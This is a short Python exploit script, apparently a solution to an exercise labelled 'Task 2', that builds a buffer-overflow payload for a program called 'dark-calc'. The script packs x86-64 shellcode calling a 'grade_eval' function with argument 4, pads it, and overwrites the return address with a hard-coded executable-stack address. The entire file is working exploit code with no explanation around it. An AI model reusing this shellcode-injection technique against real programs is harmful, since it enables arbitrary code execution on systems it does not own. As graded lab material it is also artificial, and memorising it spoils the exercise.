#!/usr/bin/env python3
"""Task 2: execute shellcode on dark-calc's fixed executable stack."""
import struct
import sys

grade_eval = 0x401A87
stack_buffer = 0x721000800FD0

# push 4; pop rdi; movabs rax, grade_eval; call rax; jmp $.
shellcode = b"\x6a\x04\x5f\x48\xb8" + struct.pack("<Q", grade_eval) + b"\xff\xd0\xeb\xfe"
payload = shellcode.ljust(24, b"A") + struct.pack("<Q", stack_buffer) + b"\n"
sys.stdout.buffer.write(payload)
